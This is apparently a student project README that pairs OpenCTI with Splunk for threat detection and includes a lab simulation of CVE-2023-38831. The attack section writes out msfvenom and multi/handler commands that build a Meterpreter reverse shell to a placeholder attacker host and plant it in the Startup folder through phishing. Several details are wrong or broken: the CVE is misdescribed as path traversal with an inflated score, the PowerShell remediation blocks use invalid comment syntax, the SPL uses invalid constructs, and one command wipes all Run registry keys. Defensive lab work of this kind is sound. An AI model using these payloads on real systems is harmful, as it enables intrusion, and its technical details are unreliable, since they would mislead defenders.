# Cyber Threat Intelligence System & Security Monitoring Integration

## Table of Contents
- [Introduction](#introduction)
- [System Architecture](#system-architecture)
- [Key Features](#key-features)
- [Attack Simulation (CVE-2023-38831)](#attack-simulation-cve-2023-38831)
- [Detection & Response](#detection--response)
- [Technologies Used](#technologies-used)
- [Project Contributors](#project-contributors)

---

## Introduction

This project presents a comprehensive **Cyber Threat Intelligence (CTI) System** integrated with **Network Security Monitoring (NSM)** capabilities to detect, analyze, and respond to advanced cyber threats in real-time. The system leverages cutting-edge threat intelligence platforms and Security Information and Event Management (SIEM) technologies to establish a robust defense posture against sophisticated threat actors and malware campaigns.

The platform is designed to:
- **Aggregate and enrich** Indicators of Compromise (IoCs) from multiple threat feeds
- **Correlate security events** across network infrastructure
- **Automate threat detection** through behavioral and signature-based analysis
- **Facilitate rapid incident response** with actionable intelligence and forensic capabilities

This proof-of-concept implementation demonstrates the integration of OpenCTI threat intelligence platform with Splunk Enterprise SIEM, establishing a holistic security monitoring framework for enterprise defense operations.

---

## System Architecture

### High-Level Architecture Overview

```
┌─────────────────────────────────────────────────────────────────┐
│                   THREAT INTELLIGENCE LAYER                      │
│                                                                   │
│  ┌──────────────────────┐      ┌──────────────────────────┐    │
│  │  OpenCTI Platform    │◄────►│  STIX/TAXII Feeds       │    │
│  │  (CTI Hub)           │      │  (IoC Aggregation)      │    │
│  └──────────────────────┘      └──────────────────────────┘    │
└──────────────────┬──────────────────────────────────────────────┘
                   │
                   │ (Enriched IoCs: IPs, Domains, File Hashes)
                   │
        ┌──────────▼──────────┐
        │   DATA ENRICHMENT   │
        └──────────┬──────────┘
                   │
┌──────────────────▼─────────────────────────────────────────────┐
│              SECURITY MONITORING LAYER (SIEM)                  │
│                                                                │
│  ┌────────────────────┐       ┌────────────────────────────┐ │
│  │ Splunk Enterprise  │◄──────│ Log Aggregation & Parsing │ │
│  │ (Central Analytics)│       │ (Sysmon, Windows Events)  │ │
│  └────────────────────┘       └────────────────────────────┘ │
│                                                                │
│  ┌────────────────────┐       ┌────────────────────────────┐ │
│  │ Threat Detection   │       │ Correlation Rules         │ │
│  │ Engine             │       │ (Behavioral Signatures)   │ │
│  └────────────────────┘       └────────────────────────────┘ │
└──────────────────┬─────────────────────────────────────────────┘
                   │
        ┌──────────▼──────────┐
        │ ALERTING & RESPONSE │
        │ - Alerts            │
        │ - Dashboards        │
        │ - Automated Actions │
        └────────────────────┘
```

[Insert Image Here: System Architecture Diagram]

### Data Flow Architecture

| Layer | Component | Function |
|-------|-----------|----------|
| **Threat Intelligence** | OpenCTI | Aggregates, stores, and manages CTI from multiple sources |
| **Data Collection** | Sysmon / Windows Event Logs | Captures system and network activities |
| **Data Ingestion** | Splunk Forwarder | Transmits events to central SIEM |
| **Analytics & Correlation** | Splunk Enterprise | Processes logs, applies detection rules, creates alerts |
| **Incident Response** | Automation Tools | Executes containment actions (C2 blocking, process termination) |

---

## Key Features

### 1. **Cyber Threat Intelligence Integration**

- **IoC Enrichment**: Seamless integration of OpenCTI with Splunk Enterprise enables real-time enrichment of network traffic and endpoint data against known malicious indicators
- **STIX/TAXII Compliance**: Support for standardized threat intelligence exchange formats enabling interoperability with external threat feeds and ISACs
- **Intelligence Correlation**: Automated correlation of IoCs with network events to identify threat presence and compromise indicators

### 2. **Network Security Monitoring (NSM) Implementation**

- **Comprehensive Endpoint Monitoring**: Deployment of Sysmon for advanced process tracking, file system modifications, and network connection monitoring
- **Behavioral Analysis**: Detection of anomalous process execution chains, privilege escalation attempts, and lateral movement patterns
- **Real-Time Alerting**: Immediate notification of suspicious activities through Splunk detection rules and automated workflows

### 3. **Incident Detection & Response Automation**

- **Signature-Based Detection**: Detection of known malicious artifacts (file hashes, C2 domains, malicious IP addresses)
- **Behavioral Detection**: Identification of attack patterns including:
  - Abnormal process spawning and command execution
  - Registry modification patterns indicative of persistence mechanisms
  - Suspicious network connections to C2 infrastructure
- **Automated Response Actions**:
  - C2 domain/IP blocking at network perimeter
  - Isolation of compromised endpoints
  - Termination of malicious processes
  - Forensic evidence collection and preservation

### 4. **Advanced Threat Simulation & Validation**

- **Controlled Attack Scenarios**: Safe reproduction of real-world attack vectors for testing detection capabilities
- **Incident Response Drill**: Validation of detection and response procedures through tabletop exercises
- **Security Posture Assessment**: Identification of detection gaps and improvement opportunities

---

## Attack Simulation (CVE-2023-38831)

### Vulnerability Overview

| Attribute | Details |
|-----------|---------|
| **CVE ID** | CVE-2023-38831 |
| **Affected Software** | WinRAR (versions < 6.23) |
| **Vulnerability Type** | Arbitrary File Extraction Path Traversal |
| **Severity** | **CRITICAL** (CVSS 9.8) |
| **Impact** | Remote Code Execution (RCE) |

### Attack Chain Analysis

#### Phase 1: Initial Compromise
```
1. Attacker crafts malicious RAR archive with path traversal payload
2. Archive contains backdoored executable (e.g., reverse shell)
3. Victim extracts archive using vulnerable WinRAR version
4. Path traversal allows placement of payload in startup directory
```

[Insert Image Here: WinRAR Exploitation Flow Diagram]

#### Phase 2: Persistence & Execution
```
Startup Location: %AppData%\Microsoft\Windows\Start Menu\Programs\Startup\
OR: %ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup\

Upon next user login:
  └─► Malicious executable automatically executed with user privileges
      └─► Reverse shell established to attacker C2 server
```

#### Phase 3: Command & Control (C2)
```
Reverse Shell Characteristics:
  - Protocol: TCP/IP (customizable port)
  - Connection: Attacker-initiated from victim to C2 server
  - Payload: Metasploit meterpreter or custom reverse shell
  - Capabilities: Command execution, file transfer, lateral movement
```

### Proof-of-Concept Simulation

**Test Environment:**
- **Target OS**: Windows 10 / Windows Server 2019
- **WinRAR Version**: 6.22 (vulnerable)
- **Payload**: Metasploit Meterpreter (TCP reverse shell)
- **C2 Server**: Kali Linux with multi/handler listener

**Execution Steps:**
1. **Payload Generation**
   ```bash
   msfvenom -p windows/meterpreter/reverse_tcp \
     LHOST=<attacker-ip> LPORT=4444 \
     -f exe -o malicious.exe
   ```

2. **Archive Crafting** (WinRAR path traversal exploitation)
   ```
   Create RAR archive with payload at:
   ../../../../ProgramData/Microsoft/Windows/Start Menu/Programs/Startup/
   ```

3. **C2 Handler Activation** (Kali Linux)
   ```bash
   msfconsole -x "use exploit/multi/handler; \
   set PAYLOAD windows/meterpreter/reverse_tcp; \
   set LHOST <attacker-ip>; set LPORT 4444; run"
   ```

4. **Social Engineering Delivery**
   - Phishing email with malicious RAR attachment
   - Victim extracts archive
   - Malicious executable placed in Startup folder

[Insert Image Here: Demo CVE-2023-38831 Exploitation Screenshot]

---

## Detection & Response

### Detection Strategy

#### 1. **Signature-Based Detection**

**IoC Repository Integration:**
- File hash matching against known malicious payloads
- C2 domain and IP reputation lookup via OpenCTI
- Registry modification patterns associated with persistence

**Splunk Detection Rules:**

```spl
/* Detect WinRAR suspicious extraction to startup directories */
index=sysmon EventCode=11 
  TargetFilename IN (
    "*\\Startup\\*.exe",
    "*\\Startup\\*.dll",
    "*\\Startup\\*.scr"
  )
  process_name="WinRAR.exe"
| stats count by TargetFilename, Image, User
| where count > 0
```

```spl
/* Detect meterpreter reverse shell C2 communication */
index=main dest_port IN (4444,5555,8080,8443)
  (dest_ip IN (
    "threat_feed_ips" /* Enriched from OpenCTI */
  ) OR dest_domain IN (
    "threat_feed_domains" /* Enriched from OpenCTI */
  ))
| stats count, values(dest) by src, process_name
| where count > 5
```

#### 2. **Behavioral Detection**

**Process Execution Anomalies:**
- WinRAR spawning child processes (should be restricted)
- Suspicious process startup from Startup directory
- Reverse shell indicators (netstat, suspicious network listeners)

**Splunk Behavioral Analysis:**

```spl
/* Detect unusual process chains from Startup directory */
index=sysmon EventCode=1 
  ParentImage LIKE "%Startup%"
  (CommandLine LIKE "%cmd%" OR CommandLine LIKE "%powershell%")
| stats count, values(CommandLine) by ParentImage, Image, User
| anomalies count
```

```spl
/* Detect meterpreter characteristic network behavior */
index=sysmon EventCode=3
  DestinationPort NOT IN (21,22,25,53,80,443,445,3389)
  DestinationIp NOT IN (
    "10.0.0.0/8",
    "172.16.0.0/12",
    "192.168.0.0/16"
  )
| stats count by SourceIp, DestinationIp, DestinationPort, ProcessName
| where count > 10
```

### Response Procedures

#### **Tier 1: Immediate Containment**

1. **Network Isolation**
   ```
   Action: Block C2 communication at firewall level
   - Destination IP: Add to firewall blocklist
   - Destination Domain: Block DNS resolution
   - Port: Add ingress/egress rule
   Automation: Splunk playbook → Firewall API integration
   ```

2. **Endpoint Quarantine**
   ```
   Action: Isolate compromised host from network
   - Disable network adapter via WMI/PS Remoting
   - Move to isolated VLAN
   - Preserve memory and disk for forensics
   Status: Alert SOC team for manual verification
   ```

#### **Tier 2: Active Threat Termination**

3. **Process Termination**
   ```powershell
   /* Terminate reverse shell processes */
   Get-Process | Where-Object {
     $_.ProcessName -match "meterpreter|implant|beacon"
   } | Stop-Process -Force
   
   /* Remove startup persistence */
   Remove-Item -Path "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\*.exe" -Force
   ```

4. **Artifact Removal**
   ```powershell
   /* Remove malicious files */
   Remove-Item -Path "C:\malicious.exe" -Force
   
   /* Clean registry artifacts */
   Remove-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run\*" -Force
   ```

#### **Tier 3: Forensic Investigation**

5. **Evidence Preservation**
   ```
   Collect:
   - Process memory dump
   - Disk forensic image
   - Event logs (Sysmon, Windows Security)
   - Network traffic PCAP (if available)
   
   Timeline:
   - Process creation/termination times
   - File modification dates
   - Network connection timestamps
   ```

6. **Root Cause Analysis**
   ```
   Investigation:
   - Lateral movement scope
   - Data exfiltration assessment
   - Persistence mechanisms verification
   - Attack vector confirmation
   ```

### Response Automation Workflow

```
┌─────────────────────┐
│ Alert Triggered     │
│ (Splunk Detection)  │
└────────┬────────────┘
         │
         ▼
┌─────────────────────────────┐
│ Incident Classification     │
│ - Severity Assessment       │
│ - False Positive Filter     │
└────────┬────────────────────┘
         │
         ▼
┌──────────────────────────────────────┐
│ Automated Response Initiation        │
├──────────────────────────────────────┤
│ ✓ Block C2 IP/Domain (Firewall API) │
│ ✓ Isolate Endpoint (Network)        │
│ ✓ Kill Process (WMI/PS Remote)      │
│ ✓ Collect Forensics (KAPE, etc.)    │
└────────┬─────────────────────────────┘
         │
         ▼
┌─────────────────────────────┐
│ Notification & Escalation   │
│ - SOC Dashboard Alert       │
│ - Email/Slack Notification │
│ - Ticket Creation (ITSM)    │
└─────────────────────────────┘
```

[Insert Image Here: Splunk Detection Dashboard Screenshot]
[Insert Image Here: Alert Response Workflow]

---

## Technologies Used

### Threat Intelligence & Data Enrichment

| Tool | Version | Purpose |
|------|---------|---------|
| **OpenCTI** | Latest | Open-source threat intelligence platform for CTI aggregation, enrichment, and management |
| **STIX 2.1** | 2.1 | Structured Threat Information Expression format for standardized IoC representation |
| **TAXII 2.1** | 2.1 | Trusted Automated Exchange of Indicator Information protocol for automated threat feed integration |

### Security Monitoring & SIEM

| Tool | Version | Purpose |
|------|---------|---------|
| **Splunk Enterprise** | 9.x+ | Central SIEM platform for log aggregation, analysis, correlation, and threat detection |
| **Sysmon** | 14.x+ | Advanced system monitoring tool capturing process, network, and registry activities on Windows endpoints |
| **Windows Event Logs** | Native | Native Windows security and system event logging (Security, System, Application channels) |

### Penetration Testing & Exploitation

| Tool | Purpose |
|------|---------|
| **Kali Linux** | Penetration testing platform with integrated security tools |
| **Metasploit Framework** | Exploitation framework for payload generation and C2 operations |
| **msfvenom** | Payload generator for creating reverse shells and backdoors |
| **multi/handler** | Multi-stage payload handler for managing C2 connections |

### Development & Automation

| Tool | Purpose |
|------|---------|
| **Python 3.x** | Scripting for automation, IoC processing, and custom detection rules |
| **PowerShell 5.0+** | Windows automation for endpoint remediation and incident response |
| **Bash/Shell Scripts** | Linux automation and tool orchestration on Kali Linux |

### Network & Infrastructure

| Component | Purpose |
|-----------|---------|
| **TCP/IP** | Network communication protocol for C2 connections and data exfiltration simulation |
| **DNS** | Domain resolution and C2 communication channel |
| **Firewall Rules** | Network access control for C2 blocking and endpoint isolation |

### Optional Integration Tools

- **Elasticsearch** - Optional log storage backend for Splunk
- **Kibana** - Log visualization complement
- **SecurityOnion** - Alternative NSM platform
- **Zeek (Bro)** - Network Intelligence Engine for network monitoring

---

## Project Contributors

- **Hoàng Văn Tài** - Information Security Student, Project Lead
  - Research: Network Security Monitoring (NSM) Architecture
  - Configuration: WinRAR vulnerability detection in Splunk
  - Implementation: Threat detection rules and incident response automation

---

## Installation & Deployment

### Prerequisites

- Windows 10/Server 2019+ (for endpoint monitoring)
- Kali Linux (for attack simulation)
- Splunk Enterprise license (or free tier)
- OpenCTI instance (Docker-based deployment recommended)
- Python 3.8+
- PowerShell 5.0+

### Quick Start

1. **Deploy OpenCTI**
   ```bash
   docker-compose up -d opencti
   ```

2. **Install Sysmon on Windows**
   ```powershell
   .\Sysmon.exe -i -accepteula
   ```

3. **Configure Splunk Forwarder**
   - Point to Splunk Enterprise indexer
   - Configure Sysmon event ingestion

4. **Load Detection Rules into Splunk**
   - Import provided SPL detection rules
   - Configure alert actions for automated response

5. **Connect OpenCTI to Splunk**
   - Configure API integration
   - Enable IoC enrichment for search results

---

## Disclaimer

⚠️ **Important**: This project is intended for **educational and authorized security testing purposes only**. 

- All attack simulations must be conducted in **isolated lab environments**
- Unauthorized access to computer systems is **illegal**
- Comply with all applicable laws and regulations in your jurisdiction
- Obtain proper authorization before conducting any security testing

---

## References & Resources

- [OpenCTI Documentation](https://docs.opencti.io/)
- [Splunk Threat Research Lab](https://research.splunk.com/)
- [MITRE ATT&CK Framework](https://attack.mitre.org/)
- [CVE-2023-38831 Analysis](https://nvd.nist.gov/vuln/detail/CVE-2023-38831)
- [Sysmon Documentation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)
- [Metasploit Framework Guide](https://docs.rapid7.com/metasploit/)

---

**Last Updated**: April 2026  
**License**: Educational Use  
**Repository**: [Your GitHub Repository URL]
